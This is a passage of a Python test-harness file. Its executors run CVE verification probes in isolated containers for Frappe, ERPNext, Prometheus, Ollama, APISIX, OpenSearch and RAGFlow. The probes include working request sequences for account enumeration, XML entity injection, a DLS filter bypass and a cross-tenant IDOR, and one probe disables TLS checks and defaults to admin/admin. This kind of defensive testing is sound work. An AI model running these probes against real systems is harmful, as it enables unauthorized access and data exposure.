"""Product-backed executors for the traditional/supporting scenarios (D2).

Each executor drives the deployed product through a bounded, first-party
probe that runs inside the isolated single-target profile (via
`docker exec <project>-integration-1 python -c <fixed probe>`). The probe
sources below are compiled into this repository, never taken from manifests,
and only receive the scenario fixture through one environment variable.
"""
from __future__ import annotations

from pathlib import Path
from typing import Any
import hashlib
import json
import subprocess
import time

from .executors import (
    ExecutionContext,
    ExecutionResult,
    ExecutorFailure,
    register,
)


PROBE_INPUT_ENV = "OA_DEFECT_PROBE_INPUT"
PROBE_ADMIN_PASSWORD_ENV = "OA_DEFECT_PROBE_ADMIN_PASSWORD"


def run_container_probe(
    context: ExecutionContext,
    project: str,
    service: str,
    probe_source: str,
    payload: dict[str, Any],
    env_extras: dict[str, str] | None = None,
    python_bin: str = "python",
) -> dict[str, Any]:
    if not project:
        raise ExecutorFailure("scenario requires a provisioned single-target runtime")
    remaining = max(int(context.deadline_epoch - time.time()), 5)
    # channel images differ in their interpreter layout (e.g. ragflow 0.13
    # ships no bare `python`); fall back across the common names once
    candidates = [python_bin] + [name for name in ("python3", "python") if name != python_bin]
    completed = None
    for index, interpreter in enumerate(candidates):
        command = ["docker", "exec"]
        for key, value in (env_extras or {}).items():
            command += ["-e", f"{key}={value}"]
        command += [
            "-e",
            f"{PROBE_INPUT_ENV}={json.dumps(payload, sort_keys=True)}",
            f"{project}-{service}-1",
            interpreter,
            "-c",
            probe_source,
        ]
        try:
            completed = subprocess.run(
                command, text=True, capture_output=True, timeout=remaining, check=False
            )
        except subprocess.TimeoutExpired as exc:
            raise ExecutorFailure(f"container probe timed out in {service}") from exc
        combined = completed.stderr + completed.stdout
        if completed.returncode != 0 and "executable file not found" in combined:
            continue
        break
    if completed is None or completed.returncode != 0:
        detail = (completed.stderr if completed else "").strip()[:300]
        stdout = (completed.stdout if completed else "").strip()[:120]
        raise ExecutorFailure(
            f"container probe failed in {service}: rc={completed.returncode if completed else '?'} "
            f"stderr={detail!r} stdout={stdout!r}"
        )
    if len(completed.stdout.encode("utf-8")) > context.max_output_bytes:
        raise ExecutorFailure("container probe output exceeded the scenario quota")
    try:
        result = json.loads(completed.stdout)
    except json.JSONDecodeError as exc:
        raise ExecutorFailure(f"container probe returned invalid JSON: {exc}") from exc
    if not isinstance(result, dict):
        raise ExecutorFailure("container probe returned a non-object JSON payload")
    return result


def stack_env_value(stack_env_path: str, key: str) -> str:
    try:
        lines = Path(stack_env_path).read_text(encoding="utf-8").splitlines()
    except OSError as exc:
        raise ExecutorFailure(f"stack environment is unreadable: {exc}") from exc
    for line in lines:
        if line.startswith(f"{key}="):
            return line.split("=", 1)[1].strip().strip("'\"")
    raise ExecutorFailure(f"stack environment is missing {key}")


# Runs inside the integration container. Password-recovery is an anonymous
# product route; only synthetic nonexistent identities are probed, so no
# recovery mail is generated on either channel.
FRAPPE_RESET_PROBE = r"""
import json, os, urllib.error, urllib.parse, urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
probes = []
for index, identity in enumerate(spec["identities"]):
    body = urllib.parse.urlencode({"user": identity}).encode()
    request = urllib.request.Request(
        spec["baseUrl"] + "/api/method/frappe.core.doctype.user.user.reset_password",
        data=body,
        method="POST",
        headers={
            "Host": spec["hostHeader"],
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    try:
        with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"]) as response:
            status = response.status
            excerpt = response.read(spec["maxBodyBytes"]).decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        status = error.code
        excerpt = error.read(spec["maxBodyBytes"]).decode("utf-8", "replace")
    probes.append(
        {
            "index": index,
            "status": status,
            "notFound": bool(status == 404 or "not found" in excerpt.lower()),
        }
    )
print(json.dumps({"probes": probes}))
"""


@register("frappe_reset_password_enumeration_v1", operations=("probe_reset",))
def frappe_reset_password_enumeration(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-58503: recovery responses must not reveal account existence."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "baseUrl": "http://frappe:8000",
        "hostHeader": "oa.localhost",
        "identities": list(data.get("identities") or []),
        "timeoutSeconds": 10,
        "maxBodyBytes": 512,
    }
    if len(payload["identities"]) < 2:
        raise ExecutorFailure("fixture.data.identities requires two synthetic identities")
    result = run_container_probe(
        context, context.runtime.get("project", ""), "integration", FRAPPE_RESET_PROBE, payload
    )
    probes = result["probes"]
    return ExecutionResult(
        observables={
            "probe1_status": str(probes[0]["status"]),
            "probe1_not_found": "true" if probes[0]["notFound"] else "false",
            "probe2_not_found": "true" if probes[1]["notFound"] else "false",
        },
        notes=(
            "anonymous recovery requests for two synthetic nonexistent identities",
            f"statuses: {[probe['status'] for probe in probes]}",
        ),
    )


# Runs inside the integration container. Imports a bounded genericode code
# list whose CanonicalVersionUri embeds an INTERNAL entity reference; logs in
# as the site Administrator from the per-run stack env, then deletes both
# created documents so no synthetic product state survives the scenario.
ERPNEXT_GENERICODE_PROBE = r"""
import http.cookiejar, json, os, urllib.error, urllib.parse, urllib.request, uuid

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
admin_password = os.environ["OA_DEFECT_PROBE_ADMIN_PASSWORD"]
entity_value = spec["entityValue"]
xml = "".join(
    [
        '<?xml version="1.0" encoding="UTF-8"?>',
        "<!DOCTYPE CodeList [<!ENTITY syn \"" + entity_value + "\">]>",
        # erpnext's importer matches bare element names with lxml find(), so
        # the synthetic fixture carries no default XML namespace. The entity
        # reference sits inside CanonicalVersionUri, which becomes the Code
        # List document name during import.
        '<CodeList Id="synthetic-lab-code-list" Version="1.0">',
        "<Identification>",
        "<ShortName>synthetic-lab</ShortName>",
        "<Version>1.0</Version>",
        "<CanonicalUri>urn:oa-lab:codegen:synthetic</CanonicalUri>",
        "<CanonicalVersionUri>urn:oa-lab:codegen:v1:&syn;</CanonicalVersionUri>",
        "</Identification>",
        '<ColumnSet><Column Id="code" Use="required"><ShortName>code</ShortName></Column></ColumnSet>',
        '<SimpleCodeList><Row><Value ColumnRef="code">'
        "<SimpleValue>A1</SimpleValue></Value></Row></SimpleCodeList>",
        "</CodeList>",
    ]
).encode()

opener = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
)


def call(path, data=None, headers=None, method=None):
    request = urllib.request.Request(
        spec["baseUrl"] + path,
        data=data,
        method=method,
        headers={"Host": spec["hostHeader"], **(headers or {})},
    )
    try:
        with opener.open(request, timeout=spec["timeoutSeconds"]) as response:
            return response.status, response.read(spec["maxBodyBytes"]).decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read(spec["maxBodyBytes"]).decode("utf-8", "replace")


login_data = urllib.parse.urlencode({"usr": "Administrator", "pwd": admin_password}).encode()
login_status, login_body = call(
    "/api/method/login",
    data=login_data,
    headers={"Content-Type": "application/x-www-form-urlencoded"},
)
if login_status != 200:
    print(
        json.dumps(
            {
                "importSucceeded": False,
                "reason": "login failed",
                "loginStatus": login_status,
                "loginExcerpt": login_body[:200],
            }
        )
    )
    raise SystemExit(0)

boundary = "OA-LAB-" + uuid.uuid4().hex
parts = []
for name, value in (
    ("docname", ""),
    ("file_url", ""),
    ("method", spec["importMethod"]),
    ("is_private", "1"),
):
    parts.append(
        "--" + boundary + "\r\nContent-Disposition: form-data; name=\"" + name
        + "\"\r\n\r\n" + value + "\r\n"
    )
parts.append(
    "--" + boundary + "\r\nContent-Disposition: form-data; name=\"file\";"
    " filename=\"" + spec["fileName"] + "\"\r\n"
    "Content-Type: application/xml\r\n\r\n"
)
body = "".join(parts).encode() + xml + ("\r\n--" + boundary + "--\r\n").encode()
status, payload = call(
    "/api/method/upload_file",
    data=body,
    headers={"Content-Type": "multipart/form-data; boundary=" + boundary},
)
try:
    message = json.loads(payload).get("message") or {}
except json.JSONDecodeError:
    message = {}
code_list_name = str(message.get("code_list") or "")
import_succeeded = status == 200 and bool(code_list_name)

cleanup_ok = True
delete_report = []
if import_succeeded:
    # Delete the attachment first: removing the Code List cascades to its
    # File document, and a 404 afterwards means the state is already gone.
    for doctype in ("File", "Code List"):
        target_name = code_list_name if doctype == "Code List" else str(message.get("file") or "")
        delete_data = urllib.parse.urlencode({"doctype": doctype, "name": target_name}).encode()
        delete_status, delete_body = call(
            "/api/method/frappe.client.delete",
            data=delete_data,
            headers={"Content-Type": "application/x-www-form-urlencoded"},
        )
        delete_report.append(doctype + "=" + str(delete_status))
        if delete_status not in (200, 404):
            delete_report.append((delete_body or "")[:120])
            cleanup_ok = False

try:
    parsed_response = json.loads(payload)
except json.JSONDecodeError:
    parsed_response = {}
exc = str(parsed_response.get("exc") or "")
if exc:
    lines = [line.strip() for line in exc.replace("\\n", "\n").splitlines() if line.strip()]
    excerpt = " | ".join(lines[-4:])[:400]
else:
    excerpt = payload[:200]

print(
    json.dumps(
        {
            "importSucceeded": import_succeeded,
            "codeListName": code_list_name[:200],
            "entityExpanded": bool(entity_value in code_list_name),
            "syntheticStateRemoved": cleanup_ok,
            "deleteReport": "; ".join(delete_report)[:200],
            "status": status,
            "importExcerpt": excerpt,
        }
    )
)
"""


@register("erpnext_genericode_import_v1", operations=("import_genericode",))
def erpnext_genericode_import(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-44445: the code-list importer must not expand XML entities."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    project = context.runtime.get("project", "")
    stack_env = context.runtime.get("stackEnv", "")
    admin_password = stack_env_value(stack_env, "OA_FRAPPE_ADMIN_PASSWORD")
    payload = {
        "baseUrl": "http://frappe:8000",
        "hostHeader": "oa.localhost",
        "entityValue": str(data.get("entityValue") or ""),
        "fileName": str(data.get("fileName") or "synthetic-code-list.xml"),
        "importMethod": "erpnext.edi.doctype.code_list.code_list_import.import_genericode",
        "timeoutSeconds": 15,
        "maxBodyBytes": 8192,
    }
    if not payload["entityValue"]:
        raise ExecutorFailure("fixture.data.entityValue is required")
    result = run_container_probe(
        context,
        project,
        "integration",
        ERPNEXT_GENERICODE_PROBE,
        payload,
        env_extras={PROBE_ADMIN_PASSWORD_ENV: admin_password},
    )
    if result.get("importSucceeded") is False:
        raise ExecutorFailure(
            "synthetic import did not complete: "
            f"login={result.get('loginStatus')} import={result.get('status')} "
            f"import_response={str(result.get('importExcerpt'))[:200]} "
            f"login_response={str(result.get('loginExcerpt'))[:120]}"
        )
    return ExecutionResult(
        observables={
            "import_succeeded": "true" if result["importSucceeded"] else "false",
            "code_list_name": str(result.get("codeListName", ""))[:200],
            "entity_expanded": "true" if result["entityExpanded"] else "false",
        },
        notes=(
            "internal-entity genericode import executed as the scenario-scoped site administrator",
            f"synthetic document deletion: {result.get('deleteReport')}",
        ),
        scenario_state_removed=bool(result.get("syntheticStateRemoved")),
    )


# Runs inside the integration container. The metric-label XSS fix lives in
# the served web bundle, so the bounded runtime observable is which
# expression the locked runtime serves: a bare labels.__name__ concatenation
# (vulnerable) versus an escaping call wrapped around it (fixed). The call
# target is matched by short identifier so the check is independent of
# bundle minification.
PROMETHEUS_UI_PROBE = r"""
import json, os, re, urllib.parse, urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])


def fetch(url):
    try:
        with urllib.request.urlopen(url, timeout=spec["timeoutSeconds"]) as response:
            return response.read(spec["maxAssetBytes"])
    except urllib.error.HTTPError as error:
        raise SystemExit(
            f"fetch {url} returned HTTP {error.code}; body={error.read(160)!r}"
        )


html = fetch(spec["baseUrl"] + "/graph/").decode("utf-8", "replace")
scripts = re.findall(r'src="([^"]+\.js)"', html)[: spec["maxAssets"]]
if not scripts:
    raise SystemExit("no served JavaScript assets found under /graph/")
# Prometheus serves the SPA under /graph/ but mounts ./assets at the root,
# so a relative asset reference resolves against the server root, not the
# page directory.
scripts = [
    "/" + path[2:] if path.startswith("./") else path
    for path in scripts
]

# The mantine bundle renders the series legend as a minified ternary:
#   vulnerable (3.11.1):  X.__name__?X.__name__+": "
#   fixed      (3.11.2):  X.__name__?`<div><strong>${esc(X.__name__)}`
# where esc is the minified escapeHTML helper.
unescaped_pattern = re.compile(rb'__name__\?[\w$.]+__name__\s*\+\s*":\s*"')
escaped_pattern = re.compile(rb'__name__\?[^;\n]{0,80}\(\s*[\w$.]+__name__\s*\)')

unescaped = False
escaped = False
total = 0
evidence = b""
for path in scripts:
    resolved = (
        spec["baseUrl"] + path
        if path.startswith("/")
        else urllib.parse.urljoin(spec["baseUrl"] + "/graph/", path)
    )
    body = fetch(resolved)
    total += len(body)
    if unescaped_pattern.search(body):
        unescaped = True
        if evidence == b"":
            marker = unescaped_pattern.search(body)
            evidence = marker.group(0)
    elif escaped_pattern.search(body):
        escaped = True
        if evidence == b"":
            marker = escaped_pattern.search(body)
            evidence = marker.group(0)
if evidence == b"":
    marker = re.search(rb'.{0,60}__name__\?.{0,90}', body)
    if marker:
            evidence = marker.group(0)

print(
    json.dumps(
        {
            "assetCount": len(scripts),
            "assetBytes": total,
            "unescapedRendering": unescaped,
            "escapedRendering": escaped,
            "markerEvidence": evidence.decode("utf-8", "replace")[:240],
        }
    )
)
"""


@register("prometheus_metric_label_rendering_v1", operations=("render_metric_label",))
def prometheus_metric_label_rendering(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-40179: the served UI must escape metric label rendering."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "baseUrl": "http://prometheus:9090",
        "timeoutSeconds": 10,
        "maxAssets": int(data.get("maxAssets") or 8),
        "maxAssetBytes": int(data.get("maxAssetBytes") or 4194304),
    }
    result = run_container_probe(
        context, context.runtime.get("project", ""), "integration", PROMETHEUS_UI_PROBE, payload
    )
    unescaped = bool(result["unescapedRendering"])
    escaped = bool(result["escapedRendering"])
    if not unescaped and not escaped:
        raise ExecutorFailure(
            "served bundle matches neither the vulnerable nor the fixed rendering expression; "
            f"served marker evidence: {result.get('markerEvidence')}"
        )
    # A reachable unescaped legend concat is the vulnerable path; the fixed
    # bundle renders the same ternary through an escaping call instead. The
    # bundles may carry both forms in different components, so only the
    # unescaped one discriminates the channels.
    return ExecutionResult(
        observables={
            "unescaped_label_rendering": "true" if unescaped else "false",
            "served_asset_count": str(result["assetCount"]),
            "served_asset_bytes": str(result["assetBytes"]),
        },
        notes=(
            "fetched the UI bundle served by the locked Prometheus runtime through the product port",
            "marker check is independent of bundle minification",
        ),
    )


# Runs inside the integration container. Admits a small synthetic GGUF whose
# single F32 tensor declares more data than the blob contains: the vulnerable
# parser seeks past EOF silently and accepts the candidate, while the fixed
# parser rejects it because tensorEnd exceeds the file size. The blob and any
# created model live in the profile's per-run model-cache volume, and the
# probe deletes the synthetic model before returning.
OLLAMA_GGUF_PROBE = r"""
import hashlib, json, os, urllib.error, urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])


def u32(value):
    return value.to_bytes(4, "little")


def u64(value):
    return value.to_bytes(8, "little")


def gguf_string(value):
    raw = value.encode()
    return u64(len(raw)) + raw


# GGUF v3: header, then one 1-dimensional F32 tensor (16 bytes declared),
# and no tensor data section - so the declared tensor end exceeds the file.
body = b"GGUF" + u32(3) + u64(1) + u64(0)
body += gguf_string(spec["tensorName"])
body += u32(1) + u64(4) + u32(0) + u64(0)
digest = "sha256:" + hashlib.sha256(body).hexdigest()


def call(method, path, data=None, headers=None):
    request = urllib.request.Request(
        spec["baseUrl"] + path, data=data, method=method, headers=headers or {}
    )
    try:
        with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"]) as response:
            return response.status, response.read(spec["maxBodyBytes"]).decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read(spec["maxBodyBytes"]).decode("utf-8", "replace")


status, _ = call(
    "POST",
    "/api/blobs/" + digest,
    data=body,
    headers={"Content-Type": "application/octet-stream"},
)
if status not in (200, 201):
    print(json.dumps({"blobUploaded": False, "createStatus": status}))
    raise SystemExit(0)

create = json.dumps(
    {"model": spec["modelName"], "files": {spec["fileName"]: digest}, "stream": False}
).encode()
status, payload = call(
    "POST", "/api/create", data=create, headers={"Content-Type": "application/json"}
)
try:
    message = str(json.loads(payload).get("error") or "")[:300]
except json.JSONDecodeError:
    message = payload[:300]

model_deleted = True
if status == 200:
    delete_status, _ = call(
        "DELETE",
        "/api/delete",
        data=json.dumps({"model": spec["modelName"]}).encode(),
        headers={"Content-Type": "application/json"},
    )
    model_deleted = delete_status == 200

print(
    json.dumps(
        {
            "blobUploaded": True,
            "createAccepted": status == 200,
            "createStatus": status,
            "boundsError": "exceeds file size" in message,
            "modelDeleted": model_deleted,
        }
    )
)
"""


# Runs inside the integration container. Registers a lab-only APISIX route
# through the product Admin API with the forward-auth plugin pointed at a
# synthetic authorization service in the same container, sends one raw GET
# carrying a Content-Length header, and records which headers the
# authorization request actually received. The route is deleted before
# returning.
APISIX_FORWARD_AUTH_PROBE = r"""
import hashlib, http.server, json, os, socket, threading, urllib.error, urllib.request
import time

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
admin_password = os.environ.get("OA_DEFECT_PROBE_ADMIN_PASSWORD", "")
captured = []


class AuthHandler(http.server.BaseHTTPRequestHandler):
    def _answer(self):
        captured.append({k.lower(): v for k, v in self.headers.items()})
        body = b'{"result":true}'
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    do_GET = _answer
    do_POST = _answer

    def log_message(self, *args):
        pass


server = http.server.ThreadingHTTPServer(("0.0.0.0", int(spec["authPort"])), AuthHandler)
threading.Thread(target=server.serve_forever, daemon=True).start()


def call(method, url, data=None, headers=None):
    request = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"]) as response:
            return response.status, response.read(spec["maxBodyBytes"]).decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read(spec["maxBodyBytes"]).decode("utf-8", "replace")


auth_uri = "http://integration:" + str(spec["authPort"]) + "/auth"
route_body = json.dumps(
    {
        "uri": "/" + spec["routePath"] + "/*",
        "plugins": {
            "forward-auth": {"uri": auth_uri, "request_method": spec["forwardMethod"]}
        },
        "upstream": {
            "type": "roundrobin",
            "nodes": {"integration:" + str(spec["authPort"]): 1},
        },
    }
).encode()
status, body = call(
    "PUT",
    spec["adminUrl"] + "/apisix/admin/routes/" + spec["routeId"],
    data=route_body,
    headers={"X-API-KEY": admin_password, "Content-Type": "application/json"},
)
route_created = status in (200, 201)
route_deleted = None
if not route_created:
    print(json.dumps({"routeCreated": False, "routeStatus": status, "routeBody": body[:200]}))
    raise SystemExit(0)

try:
    time.sleep(0.5)
    sock = socket.create_connection(("apisix", int(spec["proxyPort"])), timeout=spec["timeoutSeconds"])
    sock.sendall(
        (
            "GET /" + spec["routePath"] + "/probe HTTP/1.1\r\n"
            "Host: apisix\r\n"
            "Content-Length: 0\r\n"
            "X-OA-Lab-Marker: " + spec["marker"] + "\r\n"
            "Connection: close\r\n\r\n"
        ).encode()
    )
    response = b""
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            break
        response += chunk
    sock.close()
    proxy_status = response.split(b"\r\n", 1)[0].decode("utf-8", "replace")[:40]
finally:
    if route_created:
        delete_status, _ = call(
            "DELETE",
            spec["adminUrl"] + "/apisix/admin/routes/" + spec["routeId"],
            headers={"X-API-KEY": admin_password},
        )
        route_deleted = delete_status == 200
server.shutdown()

auth_headers = captured[0] if captured else {}
print(
    json.dumps(
        {
            "routeCreated": route_created,
            "routeDeleted": route_deleted,
            "proxyStatus": proxy_status,
            "authSeen": bool(captured),
            "lengthForwarded": "content-length" in auth_headers,
            "expectForwarded": "expect" in auth_headers,
            "teForwarded": "transfer-encoding" in auth_headers,
            "markerForwarded": "x-oa-lab-marker" in auth_headers,
        }
    )
)
"""


# Runs inside the integration container against the deployed OpenSearch
# security plugin (demo configuration). Builds one synthetic index with a
# public and a protected document plus an alias, creates a DLS-restricted
# synthetic role/user whose read permission spans the "*" pattern, and
# searches through that pattern as the restricted user. On the vulnerable
# version a matching alias suppresses the document filter and the protected
# document leaks; the fixed version applies the filter. All synthetic state
# is deleted before returning.
OPENSEARCH_DLS_ALIAS_PROBE = r"""
import json, os, ssl, time, urllib.error, urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
context = ssl._create_unverified_context()


def call(user, password, method, path, data=None):
    request = urllib.request.Request(
        spec["baseUrl"] + path,
        data=json.dumps(data).encode() if data is not None else None,
        method=method,
        headers={"Content-Type": "application/json"},
    )
    import base64

    token = base64.b64encode((user + ":" + password).encode()).decode()
    request.add_header("Authorization", "Basic " + token)
    try:
        with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"], context=context) as response:
            return response.status, response.read(spec["maxBodyBytes"]).decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read(spec["maxBodyBytes"]).decode("utf-8", "replace")


index = spec["indexName"]
alias = spec["aliasName"]
role = spec["roleName"]
user = spec["userName"]
cleanup = []

try:
    status, _ = call(spec["adminUser"], spec["adminPassword"], "PUT", "/" + index)
    bulk = (
        '{"index":{}}\n'
        '{"dept": "public", "doc": "synthetic-public-document"}\n'
        '{"index":{}}\n'
        '{"dept": "' + spec["protectedDept"] + '", "doc": "synthetic-protected-document"}\n'
    )
    request = urllib.request.Request(
        spec["baseUrl"] + "/" + index + "/_bulk",
        data=(bulk + "\n").encode(),
        method="POST",
        headers={"Content-Type": "application/x-ndjson"},
    )
    import base64

    token = base64.b64encode((spec["adminUser"] + ":" + spec["adminPassword"]).encode()).decode()
    request.add_header("Authorization", "Basic " + token)
    with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"], context=context) as response:
        response.read()
    call(spec["adminUser"], spec["adminPassword"], "POST", "/" + index + "/_refresh")
    status, _ = call(spec["adminUser"], spec["adminPassword"], "PUT", "/" + alias)
    cleanup.append(("alias", status))
    cleanup.append(("index", 200))

    dls_filter = '{"term":{"dept":"public"}}'
    status, body = call(
        spec["adminUser"],
        spec["adminPassword"],
        "PUT",
        "/_plugins/_security/api/roles/" + role,
        {
            "index_permissions": [
                {
                    "index_patterns": ["*"],
                    "dls": dls_filter,
                    "allowed_actions": ["read"],
                }
            ]
        },
    )
    cleanup.append(("role", status))
    status, _ = call(
        spec["adminUser"],
        spec["adminPassword"],
        "PUT",
        "/_plugins/_security/api/internalusers/" + user,
        {"password": spec["userPassword"], "backend_roles": []},
    )
    cleanup.append(("user", status))
    status, _ = call(
        spec["adminUser"],
        spec["adminPassword"],
        "PUT",
        "/_plugins/_security/api/rolesmapping/" + role,
        {"users": [user]},
    )
    cleanup.append(("rolesmapping", status))

    time.sleep(1)
    status, payload = call(user, spec["userPassword"], "POST", "/*/_search", {"size": 50, "query": {"match_all": {}}})
    try:
        hits = json.loads(payload).get("hits", {}).get("total", {})
        total = hits.get("value", 0) if isinstance(hits, dict) else int(hits)
        depts = [hit["_source"].get("dept") for hit in json.loads(payload)["hits"]["hits"]]
    except (json.JSONDecodeError, KeyError, ValueError):
        total, depts = -1, []
    leaked = spec["protectedDept"] in depts
finally:
    delete_report = []
    for kind in ("rolesmapping", "user", "role"):
        kind_status, _ = call(
            spec["adminUser"],
            spec["adminPassword"],
            "DELETE",
            "/_plugins/_security/api/" + kind + "/" + (role if kind in ("role", "rolesmapping") else user),
        )
        delete_report.append(kind + "=" + str(kind_status))
    for target in (alias, index):
        delete_status, _ = call(spec["adminUser"], spec["adminPassword"], "DELETE", "/" + target)
        delete_report.append(target + "=" + str(delete_status))

print(
    json.dumps(
        {
            "totalHits": total,
            "departments": ",".join(sorted(d or "?" for d in depts)),
            "protectedLeaked": leaked,
            "cleanupReport": "; ".join(delete_report)[:200],
        }
    )
)
"""


@register("opensearch_dls_alias_search_v1", operations=("search_through_pattern",))
def opensearch_dls_alias_search(context: ExecutionContext) -> ExecutionResult:
    """CVE-2022-35980: a matching index alias must not suppress DLS filters."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "baseUrl": "https://opensearch:9200",
        "indexName": str(data.get("indexName") or ""),
        "aliasName": str(data.get("aliasName") or ""),
        "roleName": str(data.get("roleName") or ""),
        "userName": str(data.get("userName") or ""),
        "userPassword": str(data.get("userPassword") or ""),
        "protectedDept": str(data.get("protectedDept") or ""),
        "adminUser": str(data.get("adminUser") or "admin"),
        "adminPassword": str(data.get("adminPassword") or "admin"),
        "timeoutSeconds": 20,
        "maxBodyBytes": 262144,
    }
    required = ("indexName", "aliasName", "roleName", "userName", "userPassword", "protectedDept")
    missing = [key for key in required if not payload[key]]
    if missing:
        raise ExecutorFailure(f"fixture.data is missing: {missing}")
    result = run_container_probe(
        context, context.runtime.get("project", ""), "integration", OPENSEARCH_DLS_ALIAS_PROBE, payload
    )
    if int(result.get("totalHits", -1)) < 0:
        raise ExecutorFailure("restricted search did not return a parseable response")
    return ExecutionResult(
        observables={
            "total_hits": str(result["totalHits"]),
            "protected_leaked": "true" if result["protectedLeaked"] else "false",
        },
        notes=(
            f"departments visible to the restricted user: {result.get('departments')}",
            f"synthetic state deletion: {result.get('cleanupReport')}",
        ),
        scenario_state_removed="404" not in str(result.get("cleanupReport")),
    )


# Runs inside the ragflow container, where the public key and the crypto
# stack used by the product's own password handling are available. Registers
# two synthetic users, then has user B call the tenant-member add endpoint
# on user A's tenant. The vulnerable tenant_app.py performs no ownership
# check and accepts the cross-tenant operation; the fixed one answers with
# an authentication error. The synthetic invitation is revoked with A's own
# credentials before returning.
RAGFLOW_TENANT_IDOR_PROBE = r"""import base64 as b64mod
import json
import os
import urllib.error
import urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])


def encrypt_password(password):
    from Crypto.Cipher import PKCS1_v1_5 as Cipher_pkcs1_v1_5
    from Crypto.PublicKey import RSA

    key = RSA.importKey(open(spec["publicKeyPath"]).read())
    cipher = Cipher_pkcs1_v1_5.new(key)
    return b64mod.b64encode(cipher.encrypt(password.encode())).decode()


auth_value = ""
auth_bearer = True


def call(token, method, path, data=None):
    request = urllib.request.Request(
        spec["baseUrl"] + path,
        data=json.dumps(data).encode() if data is not None else None,
        method=method,
        headers={
            "Content-Type": "application/json",
            **({"Authorization": ("Bearer " + token) if auth_bearer else token} if token else {}),
        },
    )
    try:
        with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"]) as response:
            return (response.status,
                    json.loads(response.read(spec["maxBodyBytes"]).decode("utf-8", "replace")),
                    dict(response.headers))
    except urllib.error.HTTPError as error:
        raw = error.read(spec["maxBodyBytes"]).decode("utf-8", "replace")
        try:
            return error.code, json.loads(raw), {}
        except json.JSONDecodeError:
            return error.code, {"retmsg": raw[:200]}, {}


def response_ok(payload):
    # 0.13 answers "retcode"; 0.14 renamed the field to "code"
    return payload.get("code", payload.get("retcode")) == 0


def register_and_login(user):
    global auth_value, auth_bearer
    status, payload, _ = call(
        None,
        "POST",
        "/v1/user/register",
        {"nickname": user["nickname"], "email": user["email"], "password": encrypt_password(user["password"])},
    )
    registered = response_ok(payload)
    status, payload, headers = call(
        None,
        "POST",
        "/v1/user/login",
        {"email": user["email"], "password": encrypt_password(user["password"])},
    )
    if not response_ok(payload):
        raise SystemExit(json.dumps({"error": "login failed", "retmsg": str(payload.get("retmsg") or payload.get("message") or "")[:160]}))
    data = payload.get("data") or {}
    token = data.get("access_token") or ""
    header_token = headers.get("Authorization") or ""
    tenant_id = data.get("id")
    # the two channels authenticate differently (0.13 wants the raw
    # response-header JWT verbatim; 0.14 wants "Bearer <access_token>");
    # probe /v1/user/info to pick whichever credential actually works
    for bearer, value in ((False, header_token), (True, token)):
        if not value:
            continue
        status, info, _ = call(value, "GET", "/v1/user/info")
        if response_ok(info) or status == 200:
            global auth_value, auth_bearer
            auth_bearer = bearer
            auth_value = value
            break
    else:
        raise SystemExit(json.dumps({"error": "no working credential in login response"}))
    if not tenant_id:
        raise SystemExit(json.dumps({"error": "login response missing tenant id"}))
    return auth_value, tenant_id, registered


owner_token, owner_tenant, owner_registered = register_and_login(spec["ownerUser"])
member_token, member_tenant, member_registered = register_and_login(spec["memberUser"])

status, payload, _ = call(
    member_token,
    "POST",
    "/v1/tenant/" + owner_tenant + "/user",
    {"email": spec["memberUser"]["email"]},
)
code = payload.get("code", payload.get("retcode"))
retmsg = str(payload.get("retmsg") or payload.get("message") or "")[:160]
accepted = code == 0

cleanup_report = []
if accepted:
    owner_status, member_list, _ = call(
        owner_token, "GET", "/v1/tenant/" + owner_tenant + "/user/list"
    )
    members = (
        member_list.get("data", {}).get("users", [])
        if isinstance(member_list.get("data"), dict)
        else member_list.get("data", [])
    )
    member_ids = [u.get("user_id") or u.get("id") for u in members]
    for candidate in member_ids:
        if candidate and candidate != owner_tenant:
            delete_status, _, _ = call(
                owner_token,
                "DELETE",
                "/v1/tenant/" + owner_tenant + "/user/" + str(candidate),
            )
            cleanup_report.append("revoke=" + str(delete_status))

print(
    json.dumps(
        {
            "crossTenantAddAccepted": accepted,
            "responseCode": code,
            "responseMessage": retmsg,
            "ownerTenant": owner_tenant,
            "cleanupReport": "; ".join(cleanup_report) or "nothing-to-revoke",
        }
    )
)
"""


@register("ragflow_tenant_idor_v1", operations=("cross_tenant_add",))
def ragflow_tenant_idor(context: ExecutionContext) -> ExecutionResult:
    """CVE-2025-25282: tenant membership management must check ownership."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "baseUrl": "http://localhost:9380",
        "publicKeyPath": "/ragflow/conf/public.pem",
        "ownerUser": {
            "nickname": str(data.get("ownerNickname") or ""),
            "email": str(data.get("ownerEmail") or ""),
            "password": str(data.get("userPassword") or ""),
        },
        "memberUser": {
            "nickname": str(data.get("memberNickname") or ""),
